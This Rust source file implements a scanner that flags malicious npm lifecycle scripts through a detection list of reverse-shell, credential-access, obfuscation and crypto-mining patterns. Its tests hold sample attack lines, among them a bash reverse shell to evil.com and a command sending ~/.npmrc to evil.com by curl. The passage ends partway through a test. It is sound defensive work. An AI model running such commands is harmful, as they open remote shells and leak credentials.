//! npm package content scanner for supply chain attack detection.
//!
//! Scans `package.json` lifecycle scripts and referenced script files for
//! patterns commonly used in malicious npm packages (reverse shells,
//! data exfiltration, obfuscated execution, etc.).
//!
//! # Security properties
//!
//! - Pattern matching is **case-insensitive** to prevent evasion via mixed case.
//! - Script file paths are checked for **path traversal** before reading.
//! - File reads are **bounded** (1 MB for `package.json`, 5 MB for scripts)
//!   to prevent denial-of-service via oversized files.
//! - Multiple script runners are recognised: `node`, `sh`, `bash`, `python`,
//!   `python3`.

use std::path::{Path, PathBuf};

use serde::Deserialize;

/// Maximum size for `package.json` files (1 MB).
const MAX_PACKAGE_JSON_SIZE: u64 = 1_024 * 1_024;

/// Maximum size for script files (5 MB).
const MAX_SCRIPT_FILE_SIZE: u64 = 5 * 1_024 * 1_024;

/// Risk level assigned to a scanned package.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum RiskLevel {
    /// No suspicious patterns detected.
    Low,
    /// Some suspicious patterns detected (review recommended).
    Medium,
    /// Strong indicators of malicious behaviour.
    High,
    /// Critical indicators (known attack patterns).
    Critical,
}

impl std::fmt::Display for RiskLevel {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Low => write!(f, "low"),
            Self::Medium => write!(f, "medium"),
            Self::High => write!(f, "high"),
            Self::Critical => write!(f, "critical"),
        }
    }
}

/// A single finding from the scanner.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    /// Which lifecycle script or file the pattern was found in.
    pub source: String,
    /// Human-readable description of the pattern.
    pub pattern: String,
    /// Risk level of this individual finding.
    pub level: RiskLevel,
}

/// Complete scan result for a package.
#[derive(Debug, Clone)]
pub struct ScanResult {
    /// The package directory that was scanned.
    pub package_dir: PathBuf,
    /// Overall risk level (maximum of all findings, or `Low` if none).
    pub risk: RiskLevel,
    /// Individual findings.
    pub findings: Vec<Finding>,
    /// Warnings about files that could not be scanned (oversized, missing, etc.).
    pub warnings: Vec<String>,
}

/// Lifecycle script keys that are checked for malicious patterns.
const LIFECYCLE_SCRIPTS: &[&str] = &[
    "preinstall",
    "install",
    "postinstall",
    "preuninstall",
    "uninstall",
    "postuninstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "prepack",
    "postpack",
];

/// Patterns that indicate potentially malicious npm lifecycle scripts.
///
/// All patterns are stored lowercase and matched against lowercased content
/// to prevent case-based evasion (M9).
const MALICIOUS_PATTERNS: &[(&str, &str, RiskLevel)] = &[
    // Network exfiltration
    (
        "child_process",
        "child_process module import (command execution)",
        RiskLevel::Critical,
    ),
    (
        "exec(",
        "exec() call (arbitrary command execution)",
        RiskLevel::High,
    ),
    (
        "execsync(",
        "execSync() call (synchronous command execution)",
        RiskLevel::High,
    ),
    ("spawn(", "spawn() call (process spawning)", RiskLevel::High),
    (
        "eval(",
        "eval() call (dynamic code execution)",
        RiskLevel::Critical,
    ),
    (
        "function(",
        "function constructor (potential code generation)",
        RiskLevel::Medium,
    ),
    // Network
    (
        "http.get(",
        "HTTP GET request in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "https.get(",
        "HTTPS GET request in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "http.request(",
        "HTTP request in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "https.request(",
        "HTTPS request in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "net.connect(",
        "TCP connection in lifecycle script",
        RiskLevel::High,
    ),
    (
        "dgram.createsocket(",
        "UDP socket in lifecycle script",
        RiskLevel::High,
    ),
    // NOTE: `fetch(` and `| sh` / `| bash` are matched via whitespace-tolerant
    // helpers in `check_patterns` so global `fetch(...)` and `| sh` / `| bash`
    // with spaces are always caught.
    (
        "xmlhttprequest",
        "XMLHttpRequest in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "new websocket(",
        "WebSocket connection in lifecycle script",
        RiskLevel::High,
    ),
    // Filesystem
    (
        "fs.readfile",
        "filesystem read in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "fs.writefile",
        "filesystem write in lifecycle script",
        RiskLevel::Medium,
    ),
    (
        "fs.readdir",
        "directory listing in lifecycle script",
        RiskLevel::Medium,
    ),
    // Obfuscation
    (
        "buffer.from(",
        "Buffer.from() (potential data encoding)",
        RiskLevel::Medium,
    ),
    ("base64", "base64 encoding/decoding", RiskLevel::Medium),
    (
        "\\x",
        "hex escape sequence (potential obfuscation)",
        RiskLevel::Medium,
    ),
    (
        "fromcharcode",
        "String.fromCharCode (potential obfuscation)",
        RiskLevel::High,
    ),
    (
        "charcodeat",
        "charCodeAt (potential obfuscation)",
        RiskLevel::Medium,
    ),
    // Environment/credential access
    (
        "process.env",
        "environment variable access",
        RiskLevel::Medium,
    ),
    (".ssh/", "SSH directory access", RiskLevel::Critical),
    (
        ".npmrc",
        ".npmrc access (credential theft)",
        RiskLevel::Critical,
    ),
    (".aws/", "AWS credentials access", RiskLevel::Critical),
    ("etc/passwd", "/etc/passwd access", RiskLevel::Critical),
    ("etc/shadow", "/etc/shadow access", RiskLevel::Critical),
    // Reverse shell patterns
    (
        "/dev/tcp/",
        "Bash reverse shell pattern",
        RiskLevel::Critical,
    ),
    (
        "bash -i",
        "Interactive bash (reverse shell)",
        RiskLevel::Critical,
    ),
    (
        "nc -e",
        "netcat with execute (reverse shell)",
        RiskLevel::Critical,
    ),
    (
        "ncat -e",
        "ncat with execute (reverse shell)",
        RiskLevel::Critical,
    ),
    // Crypto mining
    (
        "stratum+tcp",
        "crypto mining pool connection",
        RiskLevel::Critical,
    ),
    ("coinhive", "Coinhive crypto miner", RiskLevel::Critical),
    (
        "cryptonight",
        "CryptoNight mining algorithm",
        RiskLevel::Critical,
    ),
    // Python-specific (for multi-runner support)
    (
        "subprocess",
        "subprocess module (command execution)",
        RiskLevel::High,
    ),
    (
        "os.system(",
        "os.system() call (command execution)",
        RiskLevel::High,
    ),
    (
        "os.popen(",
        "os.popen() call (command execution)",
        RiskLevel::High,
    ),
    (
        "__import__",
        "__import__() call (dynamic import)",
        RiskLevel::High,
    ),
    (
        "importlib",
        "importlib (dynamic module loading)",
        RiskLevel::Medium,
    ),
    // Shell-specific
    (
        "curl ",
        "curl command (network download)",
        RiskLevel::Medium,
    ),
    (
        "wget ",
        "wget command (network download)",
        RiskLevel::Medium,
    ),
];

/// Partial representation of `package.json`, preserving raw JSON values for
/// `"scripts"` so a single non-string entry cannot fail deserialization and
/// bypass scanning of other lifecycle scripts.
#[derive(Debug, Deserialize, Default)]
struct PackageJson {
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    scripts: Option<serde_json::Value>,
}

/// Record a finding and raise `result.risk` if the finding is more severe.
fn push_finding(result: &mut ScanResult, source: String, pattern: String, level: RiskLevel) {
    if level > result.risk {
        result.risk = level;
    }
    result.findings.push(Finding {
        source,
        pattern,
        level,
    });
}

/// Resolve a package file (`package.json` or `binding.gyp`), safely following
/// symlinks that stay within the package directory or its workspace/store root
/// (e.g. `node_modules/.pnpm` or npm/yarn workspace symlinks), while rejecting
/// symlinks that escape to unrelated host locations.
fn resolve_safe_package_file(package_dir: &Path, file_path: &Path) -> Result<PathBuf, String> {
    let Ok(meta) = std::fs::symlink_metadata(file_path) else {
        return Ok(file_path.to_path_buf());
    };

    if !meta.file_type().is_symlink() {
        return Ok(file_path.to_path_buf());
    }

    let canon_target = std::fs::canonicalize(file_path).map_err(|e| {
        format!(
            "symlinked {} cannot be resolved safely: {e}",
            file_path.display()
        )
    })?;
    let canon_pkg_dir = std::fs::canonicalize(package_dir).map_err(|e| {
        format!(
            "package directory {} cannot be canonicalised: {e}",
            package_dir.display()
        )
    })?;

    // 1. Target resides inside the package directory itself
    if canon_target.starts_with(&canon_pkg_dir) {
        return Ok(canon_target);
    }

    // 2. Target resides within the workspace/project root holding `node_modules`
    //    (covers pnpm `.pnpm` virtual stores and monorepo workspace symlinks)
    for ancestor in canon_pkg_dir.ancestors() {
        if ancestor
            .file_name()
            .is_some_and(|n| n.as_encoded_bytes().eq_ignore_ascii_case(b"node_modules"))
        {
            if let Some(workspace_root) = ancestor.parent() {
                if canon_target.starts_with(workspace_root) {
                    return Ok(canon_target);
                }
            }
        }
    }

    // 3. Target resides inside a `.pnpm` store directory
    if canon_target
        .components()
        .any(|c| c.as_os_str().as_encoded_bytes() == b".pnpm")
    {
        return Ok(canon_target);
    }

    Err(format!(
        "symlinked {} escapes package/workspace boundary to {}",
        file_path.display(),
        canon_target.display()
    ))
}

/// Scan a package directory for malicious patterns without an allowlist.
///
/// Equivalent to [`scan_package_with_allowlist`] with an empty allowlist.
#[must_use]
pub fn scan_package(package_dir: &Path) -> ScanResult {
    scan_package_with_allowlist(package_dir, &[])
}

/// Scan a package directory for malicious patterns, honouring `allowlist`
/// (matched against the parsed `package.json` `"name"` field).
///
/// Reads `package.json` (stripping any UTF-8 BOM, handling safe workspace/store
/// symlinks, and handling non-string script entries without failing open),
/// checks lifecycle scripts and all referenced script files, and scans
/// `binding.gyp` if present.
///
/// Never panics; all I/O and safety issues are captured as findings/warnings.
#[must_use]
#[allow(clippy::too_many_lines)]
pub fn scan_package_with_allowlist(package_dir: &Path, allowlist: &[String]) -> ScanResult {
    let mut result = ScanResult {
        package_dir: package_dir.to_path_buf(),
        risk: RiskLevel::Low,
        findings: Vec::new(),
        warnings: Vec::new(),
    };

    let pkg_json_path = package_dir.join("package.json");

    // Safely resolve symlinked package.json within workspace/store bounds;
    // fail closed (Critical) if a symlink escapes outside bounds.
    let resolved_pkg_json = match resolve_safe_package_file(package_dir, &pkg_json_path) {
        Ok(p) => p,
        Err(msg) => {
            push_finding(
                &mut result,
                "package.json".to_string(),
                msg.clone(),
                RiskLevel::Critical,
            );
            result.warnings.push(msg);
            return result;
        }
    };

    // Bounded read for package.json (M13) — oversized files fail closed to High
    // instead of silently returning Low/clean.
    let pkg_json_content = match bounded_read_to_string(&resolved_pkg_json, MAX_PACKAGE_JSON_SIZE) {
        Ok(content) => content,
        Err(ReadError::Oversized(size)) => {
            let msg = format!(
                "package.json is oversized ({size} bytes, limit {MAX_PACKAGE_JSON_SIZE}), skipping"
            );
            push_finding(
                &mut result,
                "package.json".to_string(),
                "oversized package.json exceeds scan limit (potential padding evasion)".to_string(),
                RiskLevel::High,
            );
            result.warnings.push(msg);
            return result;
        }
        Err(ReadError::Io(e)) => {
            result
                .warnings
                .push(format!("failed to read package.json: {e}"));
            return result;
        }
        Err(ReadError::PathTraversal(msg)) => {
            push_finding(
                &mut result,
                "package.json".to_string(),
                msg.clone(),
                RiskLevel::Critical,
            );
            result.warnings.push(msg);
            return result;
        }
    };

    // Strip leading UTF-8 BOM if present so BOM-prefixed package.json files
    // do not fail JSON parsing and silently bypass scanning.
    let pkg_json_clean = pkg_json_content
        .strip_prefix('\u{FEFF}')
        .unwrap_or(&pkg_json_content);

    let pkg: PackageJson = match serde_json::from_str(pkg_json_clean) {
        Ok(p) => p,
        Err(e) => {
            result
                .warnings
                .push(format!("failed to parse package.json: {e}"));
            return result;
        }
    };

    // Honour configured npm allowlist (matched against the parsed package name)
    if let Some(ref pkg_name) = pkg.name {
        if allowlist.iter().any(|allowed| allowed == pkg_name) {
            return result;
        }
    }

    // Inspect "scripts" map (parsed as HashMap<String, Value> so non-string
    // entries cannot break deserialization and hide malicious lifecycle scripts).
    match pkg.scripts {
        Some(serde_json::Value::Object(scripts_map)) => {
            for (key, value) in &scripts_map {
                let is_lifecycle = LIFECYCLE_SCRIPTS.contains(&key.as_str());
                if let serde_json::Value::String(script_content) = value {
                    if !is_lifecycle {
                        continue;
                    }
                    let findings = check_patterns(script_content, &format!("scripts.{key}"));
                    for finding in &findings {
                        if finding.level > result.risk {
                            result.risk = finding.level;
                        }
                    }
                    result.findings.extend(findings);

                    for script_path in extract_script_file_paths(script_content) {
                        scan_script_file(package_dir, &script_path, &mut result);
                    }
                } else {
                    let level = if is_lifecycle {
                        RiskLevel::High
                    } else {
                        RiskLevel::Medium
                    };
                    push_finding(
                        &mut result,
                        format!("scripts.{key}"),
                        "non-string entry in package.json scripts".to_string(),
                        level,
                    );
                }
            }
        }
        Some(serde_json::Value::Null) | None => {}
        Some(_) => {
            push_finding(
                &mut result,
                "scripts".to_string(),
                "package.json scripts field is not a JSON object".to_string(),
                RiskLevel::Medium,
            );
        }
    }

    // Scan binding.gyp if present (node-gyp runs automatically during install
    // and can execute arbitrary shell commands via `<!(...)` expansion).
    scan_binding_gyp(package_dir, &mut result);

    result
}

/// Scan `binding.gyp` in `package_dir` if present.
fn scan_binding_gyp(package_dir: &Path, result: &mut ScanResult) {
    let gyp_path = package_dir.join("binding.gyp");
    if std::fs::symlink_metadata(&gyp_path).is_err() {
        return;
    }

    let resolved = match resolve_safe_package_file(package_dir, &gyp_path) {
        Ok(p) => p,
        Err(msg) => {
            push_finding(
                result,
                "file: binding.gyp".to_string(),
                msg.clone(),
                RiskLevel::Critical,
            );
            result.warnings.push(msg);
            return;
        }
    };

    let content = match bounded_read_to_string(&resolved, MAX_SCRIPT_FILE_SIZE) {
        Ok(c) => c,
        Err(ReadError::Oversized(size)) => {
            let msg = format!(
                "binding.gyp is oversized ({size} bytes, limit {MAX_SCRIPT_FILE_SIZE}), skipping"
            );
            push_finding(
                result,
                "file: binding.gyp".to_string(),
                "oversized binding.gyp exceeds scan limit".to_string(),
                RiskLevel::High,
            );
            result.warnings.push(msg);
            return;
        }
        Err(ReadError::Io(e)) => {
            result
                .warnings
                .push(format!("failed to read binding.gyp: {e}"));
            return;
        }
        Err(ReadError::PathTraversal(msg)) => {
            push_finding(
                result,
                "file: binding.gyp".to_string(),
                msg.clone(),
                RiskLevel::Critical,
            );
            result.warnings.push(msg);
            return;
        }
    };

    if content.contains("<!(") || content.contains("<!@(") {
        push_finding(
            result,
            "file: binding.gyp".to_string(),
            "binding.gyp shell command expansion <!()".to_string(),
            RiskLevel::High,
        );
    }

    let findings = check_patterns(&content, "file: binding.gyp");
    for finding in &findings {
        if finding.level > result.risk {
            result.risk = finding.level;
        }
    }
    result.findings.extend(findings);
}

/// Check if lowercased `content` pipes output into a shell (`| sh`, `| bash`,
/// `| /bin/sh`, `| /usr/bin/bash`, `| zsh`, `| dash`, `| ksh`) with optional
/// whitespace after `|`.
fn has_pipe_to_shell(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'|' {
            // Skip `||` (logical OR is not a pipe)
            if bytes.get(i + 1) == Some(&b'|') {
                i += 2;
                continue;
            }
            let rest = lower[i + 1..].trim_start_matches(|c: char| c.is_ascii_whitespace());
            let rest = rest
                .strip_prefix("/usr/bin/")
                .or_else(|| rest.strip_prefix("/bin/"))
                .unwrap_or(rest);
            for shell in ["bash", "sh", "zsh", "dash", "ksh"] {
                if let Some(after) = rest.strip_prefix(shell) {
                    let boundary = after
                        .as_bytes()
                        .first()
                        .is_none_or(|b| !b.is_ascii_alphanumeric() && *b != b'_' && *b != b'.');
                    if boundary {
                        return true;
                    }
                }
            }
        }
        i += 1;
    }
    false
}

/// Check if lowercased `content` invokes `fetch(` (either global `fetch(...)`
/// or member `.fetch(...)`), tolerating whitespace before `(`.
fn has_fetch_call(lower: &str) -> bool {
    let bytes = lower.as_bytes();
    let needle = b"fetch";
    let mut start = 0;
    while let Some(rel) = lower[start..].find("fetch") {
        let pos = start + rel;
        let prev_ok = pos == 0
            || bytes
                .get(pos - 1)
                .is_some_and(|b| !b.is_ascii_alphanumeric() && *b != b'_');
        if prev_ok {
            let after =
                lower[pos + needle.len()..].trim_start_matches(|c: char| c.is_ascii_whitespace());
            if after.starts_with('(') {
                return true;
            }
        }
        start = pos + needle.len();
    }
    false
}

/// Check content against all malicious patterns (case-insensitive, M9).
///
/// Returns a list of findings for patterns matched in the content.
#[must_use]
pub fn check_patterns(content: &str, source: &str) -> Vec<Finding> {
    let lower_content = content.to_lowercase();
    let mut findings = Vec::new();

    for &(pattern, description, level) in MALICIOUS_PATTERNS {
        // Patterns are already lowercase
        if lower_content.contains(pattern) {
            findings.push(Finding {
                source: source.to_string(),
                pattern: description.to_string(),
                level,
            });
        }
    }

    if has_fetch_call(&lower_content) {
        findings.push(Finding {
            source: source.to_string(),
            pattern: "fetch() call in lifecycle script".to_string(),
            level: RiskLevel::Medium,
        });
    }

    if has_pipe_to_shell(&lower_content) {
        findings.push(Finding {
            source: source.to_string(),
            pattern: "piping to shell (remote code execution)".to_string(),
            level: RiskLevel::Critical,
        });
    }

    findings
}

/// Known script runners whose non-flag argument is a script file path.
const SCRIPT_RUNNERS: &[&str] = &[
    "node", "sh", "bash", "python", "python3", "python2", "ruby", "perl", "npx", "ts-node", "tsx",
    "deno", "bun",
];

/// Flags that consume an inline code snippet rather than a file path.
const INLINE_CODE_FLAGS: &[&str] = &["-e", "--eval", "-c", "-p", "--print"];

/// Flags that take a separate following argument which may itself be a local
/// preloaded script file (`node -r ./evil.js ...`).
const PRELOAD_ARG_FLAGS: &[&str] = &["-r", "--require", "--import", "--loader"];

/// Flags that take a separate non-script argument value (so we skip the value
/// instead of mistaking it for the script path).
const VALUE_TAKING_FLAGS: &[&str] = &[
    "--max-old-space-size",
    "--conditions",
    "-C",
    "--env-file",
    "-m",
    "-W",
    "-X",
    "-I",
    "-o",
    "-O",
    "-f",
    "-u",
    "--config",
    "--tsconfig",
];

/// Split a shell command string on unquoted `&&`, `||`, `;`, and `|` separators.
fn split_shell_segments(script: &str) -> Vec<&str> {
    let mut segments = Vec::new();
    let bytes = script.as_bytes();
    let mut seg_start = 0;
    let mut i = 0;
    let mut in_single = false;
    let mut in_double = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\\' && !in_single && i + 1 < bytes.len() {
            i += 2;
            continue;
        }
        if b == b'\'' && !in_double {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if !in_single && !in_double {
            if b == b';' {
                segments.push(&script[seg_start..i]);
                i += 1;
                seg_start = i;
                continue;
            }
            if (b == b'&' && bytes.get(i + 1) == Some(&b'&'))
                || (b == b'|' && bytes.get(i + 1) == Some(&b'|'))
            {
                segments.push(&script[seg_start..i]);
                i += 2;
                seg_start = i;
                continue;
            }
            if b == b'|' {
                segments.push(&script[seg_start..i]);
                i += 1;
                seg_start = i;
                continue;
            }
        }
        i += 1;
    }

    if seg_start <= script.len() {
        segments.push(&script[seg_start..]);
    }
    segments
}

/// Check if a token is a shell `VAR=value` environment assignment.
fn is_env_assignment(token: &str) -> bool {
    let Some((key, _val)) = token.split_once('=') else {
        return false;
    };
    !key.is_empty()
        && key
            .as_bytes()
            .first()
            .is_some_and(|b| b.is_ascii_alphabetic() || *b == b'_')
        && key.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// Strip matching surrounding single or double quotes from a token.
fn unquote_token(token: &str) -> &str {
    token
        .strip_prefix('"')
        .and_then(|s| s.strip_suffix('"'))
        .or_else(|| token.strip_prefix('\'').and_then(|s| s.strip_suffix('\'')))
        .unwrap_or(token)
}

/// Check if a token looks like a local script file path (for direct execution
/// like `./install.sh` or preloaded scripts like `-r ./preload.js`).
fn looks_like_local_script(token: &str) -> bool {
    if token.starts_with("./") || token.starts_with("../") || token.starts_with(".\\") {
        return true;
    }
    let lower = token.to_ascii_lowercase();
    [
        ".sh", ".bash", ".js", ".mjs", ".cjs", ".py", ".rb", ".pl", ".ts",
    ]
    .iter()
    .any(|ext| lower.ends_with(ext))
}

/// Extract all script file paths referenced across a lifecycle script command.
///
/// Handles chained commands (`&&`, `;`, `||`, `|`), `ENV=1` prefixes,
/// `/usr/bin/env`, direct `./script.sh` execution, and runner flags that take
/// separate arguments.
#[must_use]
pub fn extract_script_file_paths(script: &str) -> Vec<String> {
    let mut paths = Vec::new();

    for segment in split_shell_segments(script) {
        let tokens: Vec<&str> = segment
            .split_whitespace()
            .map(unquote_token)
            .filter(|t| !t.is_empty())
            .collect();
        if tokens.is_empty() {
            continue;
        }

        let mut idx = 0;

        // Skip leading `ENV=val` assignments
        while idx < tokens.len() && is_env_assignment(tokens[idx]) {
            idx += 1;
        }

        // Skip `env` / `/usr/bin/env` prefix, its flags, and any subsequent `ENV=val`
        if idx < tokens.len() {
            let base = tokens[idx].rsplit('/').next().unwrap_or(tokens[idx]);
            if base == "env" {
                idx += 1;
                while idx < tokens.len() {
                    let tok = tokens[idx];
                    if tok == "-u" {
                        idx += 2; // `-u VAR`
                    } else if tok.starts_with('-') || is_env_assignment(tok) {
                        idx += 1;
                    } else {
                        break;
                    }
                }
            }
        }

        if idx >= tokens.len() {
            continue;
        }

        let cmd = tokens[idx];

        // Direct script invocation (e.g. `./scripts/install.sh` or `../evil.sh`)
        if cmd.starts_with("./") || cmd.starts_with("../") || cmd.starts_with(".\\") {
            paths.push(cmd.to_string());
            continue;
        }

        let runner_base = cmd
            .rsplit(['/', '\\'])
            .next()
            .unwrap_or(cmd)
            .to_ascii_lowercase();
        let runner_name = runner_base.strip_suffix(".exe").unwrap_or(&runner_base);
        if !SCRIPT_RUNNERS.contains(&runner_name) {
            if looks_like_local_script(cmd) && !cmd.starts_with('-') {
                paths.push(cmd.to_string());
            }
            continue;
        }

        // Scan arguments after the runner
        idx += 1;
        let mut after_double_dash = false;
        while idx < tokens.len() {
            let tok = tokens[idx];
            if !after_double_dash && tok == "--" {
                after_double_dash = true;
                idx += 1;
                continue;
            }
            if !after_double_dash && tok.starts_with('-') {
                if INLINE_CODE_FLAGS.contains(&tok) {
                    // Remaining argument is inline code (already scanned by check_patterns)
                    break;
                }
                if PRELOAD_ARG_FLAGS.contains(&tok) {
                    if let Some(&arg) = tokens.get(idx + 1) {
                        if looks_like_local_script(arg) || arg.contains("..") {
                            paths.push(arg.to_string());
                        }
                    }
                    idx += 2;
                    continue;
                }
                if VALUE_TAKING_FLAGS.contains(&tok) {
                    idx += 2;
                    continue;
                }
                idx += 1;
                continue;
            }
            paths.push(tok.to_string());
            break;
        }
    }

    paths
}

/// Extract the first script file path from a lifecycle script command.
///
/// See [`extract_script_file_paths`] for full multi-command extraction.
#[must_use]
pub fn extract_script_file_path(script: &str) -> Option<String> {
    extract_script_file_paths(script).into_iter().next()
}

/// Validate that a resolved path does not escape the package directory.
///
/// Uses canonicalisation where possible, falling back to segment analysis
/// when the file does not yet exist (M10).
///
/// # Errors
///
/// Returns an error message if path traversal is detected.
fn validate_script_path(package_dir: &Path, relative_path: &str) -> Result<PathBuf, String> {
    // Reject obvious traversal in the raw path
    if relative_path.contains("..") {
        return Err(format!(
            "path traversal detected in script path: {relative_path}"
        ));
    }

    // Also reject absolute paths
    if is_absolute_script_reference(relative_path) {
        return Err(format!(
            "absolute path in script reference: {relative_path}"
        ));
    }

    let joined = package_dir.join(relative_path);

    // Try to canonicalize both paths for a definitive check
    if let (Ok(canon_dir), Ok(canon_file)) = (
        std::fs::canonicalize(package_dir),
        std::fs::canonicalize(&joined),
    ) {
        if canon_file.starts_with(&canon_dir) {
            Ok(canon_file)
        } else {
            Err(format!(
                "path traversal: {} escapes {}",
                canon_file.display(),
                canon_dir.display()
            ))
        }
    } else {
        // File may not exist yet -- rely on the `..` check above
        // and do a manual segment check
        for component in Path::new(relative_path).components() {
            if matches!(component, std::path::Component::ParentDir) {
                return Err(format!(
                    "path traversal detected in script path: {relative_path}"
                ));
            }
        }
        Ok(joined)
    }
}

fn is_absolute_script_reference(path: &str) -> bool {
    let bytes = path.as_bytes();
    Path::new(path).is_absolute()
        || path.starts_with('/')
        || path.starts_with('\\')
        || (bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':')
}

/// Read and scan a script file referenced from a lifecycle script.
fn scan_script_file(package_dir: &Path, relative_path: &str, result: &mut ScanResult) {
    // Path traversal check (M10)
    let resolved = match validate_script_path(package_dir, relative_path) {
        Ok(p) => p,
        Err(msg) => {
            result.findings.push(Finding {
                source: format!("script file: {relative_path}"),
                pattern: msg.clone(),
                level: RiskLevel::Critical,
            });
            if result.risk < RiskLevel::Critical {
                result.risk = RiskLevel::Critical;
            }
            result.warnings.push(msg);
            return;
        }
    };

    // Bounded read (M13) — oversized script files fail closed to High instead
    // of silently returning Low/clean.
    let content = match bounded_read_to_string(&resolved, MAX_SCRIPT_FILE_SIZE) {
        Ok(c) => c,
        Err(ReadError::Oversized(size)) => {
            let msg = format!(
                "script file {relative_path} is oversized ({size} bytes, limit {MAX_SCRIPT_FILE_SIZE}), skipping"
            );
            push_finding(
                result,
                format!("file: {relative_path}"),
                "oversized script file exceeds scan limit (potential padding evasion)".to_string(),
                RiskLevel::High,
            );
            result.warnings.push(msg);
            return;
        }
        Err(ReadError::Io(e)) => {
            result
                .warnings
                .push(format!("failed to read script file {relative_path}: {e}"));
            return;
        }
        Err(ReadError::PathTraversal(msg)) => {
            push_finding(
                result,
                format!("file: {relative_path}"),
                msg.clone(),
                RiskLevel::Critical,
            );
            result.warnings.push(msg);
            return;
        }
    };

    let source = format!("file: {relative_path}");
    let findings = check_patterns(&content, &source);
    for finding in &findings {
        if finding.level > result.risk {
            result.risk = finding.level;
        }
    }
    result.findings.extend(findings);
}

/// Errors that can occur during bounded file reads.
#[derive(Debug)]
enum ReadError {
    /// File exceeds the size limit.
    Oversized(u64),
    /// I/O error.
    Io(std::io::Error),
    /// Path traversal detected.
    PathTraversal(String),
}

/// Read a file to string with a size limit (M13).
///
/// Check and read the same regular file, bounding reads even if it grows.
fn bounded_read_to_string(path: &Path, max_size: u64) -> Result<String, ReadError> {
    use std::io::{Error, ErrorKind, Read};
    let file = crate::open_regular_file(path).map_err(|err| {
        if err.kind() == ErrorKind::InvalidInput {
            return ReadError::PathTraversal(format!(
                "expected a regular file, encountered symlink or special file: {}",
                path.display()
            ));
        }
        ReadError::Io(err)
    })?;
    let meta = file.metadata().map_err(ReadError::Io)?;
    if meta.len() > max_size {
        return Err(ReadError::Oversized(meta.len()));
    }
    let mut bytes = Vec::new();
    let size = file
        .take(max_size.saturating_add(1))
        .read_to_end(&mut bytes)
        .map_err(ReadError::Io)? as u64;
    if size > max_size {
        return Err(ReadError::Oversized(size));
    }
    String::from_utf8(bytes).map_err(|err| ReadError::Io(Error::new(ErrorKind::InvalidData, err)))
}

#[cfg(test)]
#[allow(clippy::expect_used, clippy::unwrap_used)]
mod tests {
    use super::*;

    // --- M9: Case-insensitive lifecycle detection ---

    #[test]
    fn test_case_insensitive_lifecycle_detection() {
        // Mixed case should still be detected
        let findings = check_patterns("Child_Process", "test");
        assert!(
            !findings.is_empty(),
            "Child_Process should be detected case-insensitively"
        );
        assert!(findings.iter().any(|f| f.pattern.contains("child_process")));

        // ALLCAPS should still be detected
        let findings = check_patterns("EVAL(something)", "test");
        assert!(
            !findings.is_empty(),
            "EVAL( should be detected case-insensitively"
        );

        // Mixed case exec
        let findings = check_patterns("ExecSync(cmd)", "test");
        assert!(
            !findings.is_empty(),
            "ExecSync( should be detected case-insensitively"
        );
    }

    #[test]
    fn test_patterns_detect_known_attacks() {
        // Reverse shell
        let findings = check_patterns("bash -i >& /dev/tcp/evil.com/4444 0>&1", "preinstall");
        assert!(findings.iter().any(|f| f.level == RiskLevel::Critical));

        // Credential theft
        let findings = check_patterns("cat ~/.npmrc | curl http://evil.com", "postinstall");
        assert!(findings.iter().any(|f| f.level == RiskLevel::Critical));

        // Crypto mining
        let findings = check_patterns("stratum+tcp://pool.mining.com", "install");
        assert!(findings.iter().any(|f| f.level == RiskLevel::Critical));
    }

    #[test]
    fn test_patterns_low_risk_for_benign_content() {
        let findings = check_patterns("echo hello world", "preinstall");
        assert!(
            findings.is_empty(),
            "benign content should have no findings"
        );
    }

    // --- M10: Path traversal prevention ---

    #[test]
    fn test_path_traversal_blocked() {
        let dir = tempfile::tempdir().expect("tempdir");

        // Direct traversal
        let result = validate_script_path(dir.path(), "../../../etc/passwd.js");
        assert!(result.is_err(), "path traversal should be blocked");

        // Hidden traversal
        let result = validate_script_path(dir.path(), "scripts/../../etc/passwd");
        assert!(result.is_err(), "hidden path traversal should be blocked");

        // Absolute path
        let result = validate_script_path(dir.path(), "/etc/passwd");
        assert!(result.is_err(), "absolute paths should be blocked");

        // Windows absolute and rooted forms should be blocked on all platforms.
        let result = validate_script_path(dir.path(), r"C:\Windows\System32\cmd.exe");
        assert!(result.is_err(), "Windows drive paths should be blocked");

        let result = validate_script_path(dir.path(), r"\Windows\System32\cmd.exe");
        assert!(result.is_err(), "Windows rooted paths should be blocked");

        let result = validate_script_path(dir.path(), r"\\server\share\install.js");
        assert!(result.is_err(), "UNC paths should be blocked");
    }

    #[test]
    fn test_valid_script_path_accepted() {
        let dir = tempfile::tempdir().expect("tempdir");
        let scripts_dir = dir.path().join("scripts");
        std::fs::create_dir(&scripts_dir).expect("create scripts dir");
        let script = scripts_dir.join("install.js");
        std::fs::write(&script, "console.log('hello')").expect("write script");

        let result = validate_script_path(dir.path(), "scripts/install.js");
        assert!(result.is_ok(), "valid script path should be accepted");
    }

    #[test]
    fn test_path_traversal_in_scan() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");
        std::fs::write(
            &pkg_json,
            r#"{"scripts":{"preinstall":"node ../../../etc/passwd.js"}}"#,
        )
        .expect("write");

        let result = scan_package(dir.path());
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.level == RiskLevel::Critical),
            "path traversal should generate critical finding"
        );
    }

    // --- M13: Bounded file reads ---

    #[test]
    fn test_oversized_package_json_skipped() {
        let dir = tempfile::tempdir().expect("tempdir");
        let pkg_json = dir.path().join("package.json");

        // Write a file larger than 1MB
